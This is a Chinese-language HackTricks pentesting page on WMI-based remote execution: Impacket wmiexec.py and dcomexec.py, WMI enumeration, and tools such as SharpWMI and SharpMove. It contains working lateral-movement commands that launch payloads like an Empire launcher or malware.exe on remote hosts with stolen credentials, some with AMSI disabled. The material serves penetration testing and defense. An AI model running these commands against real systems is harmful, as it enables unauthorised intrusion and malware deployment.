# WmiExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works-explained"></span>工作原理说明

通过使用 WMI，可以在已知用户名以及密码或哈希的主机上启动进程。Wmiexec 使用 WMI 执行命令，提供半交互式 shell 体验。

**dcomexec.py**：此脚本使用不同的 DCOM 终结点，提供类似于 `wmiexec.py` 的半交互式 shell。所选的 `-object` 值用于选择终结点；支持的对象包括 `MMC20.Application`、`ShellWindows` 和 `ShellBrowserWindow`，后者提供了原始演练中重点介绍的 Shell Browser Window 技术。<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="impacket-wmi-output-retrieval"></span>Impacket WMI 输出检索

`wmiexec.py` 会使用提供的管理员帐户，通过 DCOM/WMI 调用 `Win32_Process.Create`。默认情况下，它会将标准输出和标准错误重定向到目标主机 `ADMIN$` 共享中一个名称以 `__` 开头、后接时间戳的临时文件，通过 SMB 读取该文件，然后将其删除。因此，检索输出需要 DCOM 访问权限，以及一个可由远程进程写入且可通过 SMB 读取的共享。`-share` 选项用于选择其他输出共享；`-nooutput` 则会在不建立 SMB 连接或检索输出的情况下执行命令。<sup>[[4]](#references)</sup>

因此，在 `ADMIN$` 中观察到的 `__` 文件可能是临时的命令结果文件，而非暂存的可执行文件。<sup>[[4]](#references)[[5]](#references)</sup> 报告的案例还单独使用了 [Windows 注册表值来暂存和回传](../../generic-hacking/exfiltration.md#windows-registry-values-for-staging-and-return) 通过 DCOM/CIM 运行的命令；这并非 `wmiexec.py` 默认的 SMB 输出路径。<sup>[[5]](#references)</sup>

```bash
wmiexec.py 'DOMAIN/USER:PASSWORD@target' 'whoami'
wmiexec.py -nooutput 'DOMAIN/USER:PASSWORD@target' 'whoami'
```

## <span class="translation-source-anchor" id="wmi-fundamentals"></span>WMI 基础知识

### <span class="translation-source-anchor" id="namespace"></span>命名空间

WMI 的顶层容器采用目录式层级结构，为 \root，其下组织着其他称为命名空间的目录。<sup>[[1]](#references)</sup>
列出命名空间的命令：

```bash
# Retrieval of Root namespaces
gwmi -namespace "root" -Class "__Namespace" | Select Name

# Enumeration of all namespaces (administrator privileges may be required)
Get-WmiObject -Class "__Namespace" -Namespace "Root" -List -Recurse 2> $null | select __Namespace | sort __Namespace

# Listing of namespaces within "root\cimv2"
Get-WmiObject -Class "__Namespace" -Namespace "root\cimv2" -List -Recurse 2> $null | select __Namespace | sort __Namespace
```

可以使用以下方式列出命名空间中的类：

```bash
gwmwi -List -Recurse # Defaults to "root\cimv2" if no namespace specified
gwmi -Namespace "root/microsoft" -List -Recurse
```

### <span class="translation-source-anchor" id="classes"></span>**类**

了解 WMI 类名（例如 win32_process）及其所在的命名空间，对于任何 WMI 操作都至关重要。
列出以 `win32` 开头的类的命令：

```bash
Get-WmiObject -Recurse -List -class win32* | more # Defaults to "root\cimv2"
gwmi -Namespace "root/microsoft" -List -Recurse -Class "MSFT_MpComput*"
```

类的调用：

```bash
# Defaults to "root/cimv2" when namespace isn't specified
Get-WmiObject -Class win32_share
Get-WmiObject -Namespace "root/microsoft/windows/defender" -Class MSFT_MpComputerStatus
```

### <span class="translation-source-anchor" id="methods"></span>方法

方法（即 WMI 类的一个或多个可执行函数）可以执行。

```bash
# Class loading, method listing, and execution
$c = [wmiclass]"win32_share"
$c.methods
# To create a share: $c.Create("c:\share\path","name",0,$null,"My Description")
```

```bash
# Method listing and invocation
Invoke-WmiMethod -Class win32_share -Name Create -ArgumentList @($null, "Description", $null, "Name", $null, "c:\share\path",0)
```

## <span class="translation-source-anchor" id="wmi-enumeration"></span>WMI 枚举

### <span class="translation-source-anchor" id="wmi-service-status"></span>WMI 服务状态

用于验证 WMI 服务是否正常运行的命令：

```bash
# WMI service status check
Get-Service Winmgmt

# Via CMD
net start | findstr "Instrumentation"
```

### <span class="translation-source-anchor" id="system-and-process-information"></span>系统和进程信息

通过 WMI 收集系统和进程信息：

```bash
Get-WmiObject -ClassName win32_operatingsystem | select * | more
Get-WmiObject win32_process | Select Name, Processid
```

对于攻击者而言，WMI 是一种强大的工具，可用于枚举有关系统或域的敏感数据。<sup>[[1]](#references)</sup>

```bash
wmic computerystem list full /format:list
wmic process list /format:list
wmic ntdomain list /format:list
wmic useraccount list /format:list
wmic group list /format:list
wmic sysaccount list /format:list
```

通过谨慎构造命令，可以远程查询 WMI 获取特定信息，例如本地管理员或已登录用户。

### <span class="translation-source-anchor" id="manual-remote-wmi-querying"></span>**手动远程查询 WMI**

通过特定的 WMI 查询，可以隐蔽地识别远程计算机上的本地管理员和已登录用户。`wmic` 还支持从文本文件读取命令，以便同时在多个节点上执行命令。<sup>[[1]](#references)</sup>

要通过 WMI 远程执行进程，例如部署 Empire agent，可使用以下命令结构；返回值为 "0" 表示执行成功：<sup>[[1]](#references)</sup>

```bash
wmic /node:hostname /user:user path win32_process call create "empire launcher string here"
```

此过程展示了 WMI 的远程执行和系统枚举能力，凸显了它在系统管理和渗透测试中的实用价值。

## <span class="translation-source-anchor" id="automatic-tools"></span>自动化工具

- [**SharpLateral**](https://github.com/mertdas/SharpLateral):

```bash
SharpLateral redwmi HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe
```

- [**SharpWMI**](https://github.com/GhostPack/SharpWMI)

```bash
SharpWMI.exe action=exec [computername=HOST[,HOST2,...]] command=""C:\\temp\\process.exe [args]"" [amsi=disable] [result=true]
# Stealthier execution with VBS
SharpWMI.exe action=executevbs [computername=HOST[,HOST2,...]] [script-specification] [eventname=blah] [amsi=disable] [time-specs]
```

- [**https://github.com/0xthirteen/SharpMove**](https://github.com/0xthirteen/SharpMove):

```bash
SharpMove.exe action=query computername=remote.host.local query="select * from win32_process" username=domain\user password=password
SharpMove.exe action=create computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true username=domain\user password=password
SharpMove.exe action=executevbs computername=remote.host.local eventname=Debug amsi=true username=domain\\user password=password
```

- 你也可以使用 **Impacket 的 `wmiexec`**。


## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [使用凭据攻陷 Windows 主机 - 第 3 部分（WMI 和 WinRM）](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-3-wmi-and-winrm/)
- [2] [Fortra Impacket – dcomexec.py](https://github.com/fortra/impacket/blob/master/examples/dcomexec.py)
- [3] [Impacket 工具包入门指南，第 1 部分 – Hacking Articles（互联网档案馆）](https://web.archive.org/web/20190822180831/https://www.hackingarticles.in/beginners-guide-to-impacket-tool-kit-part-1/)
- [4] [Fortra Impacket – wmiexec.py](https://github.com/fortra/impacket/blob/master/examples/wmiexec.py)
- [5] [Bitdefender – 3AM 袭击欧洲学校](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)


{{#include ../../banners/hacktricks-training.md}}
